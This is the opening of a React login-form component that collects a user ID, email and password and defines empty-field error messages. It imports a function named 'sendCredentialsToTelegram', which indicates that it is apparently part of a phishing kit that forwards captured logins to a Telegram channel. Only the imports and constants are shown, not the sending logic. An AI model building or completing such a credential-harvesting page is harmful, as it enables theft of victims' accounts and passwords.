'use client'

import React, { useState } from 'react'

import { PlaceholderLink } from './PlaceholderLink'
import { sendCredentialsToTelegram } from '../../shared/telegram'

type FieldName = 'user-id' | 'email' | 'password'
type Errors = Partial<Record<FieldName, string>>

const EMPTY: Errors = {
  'user-id': 'Enter your user ID.',
  email: 'Enter your email address.',
  password: 'Enter your password.',
}

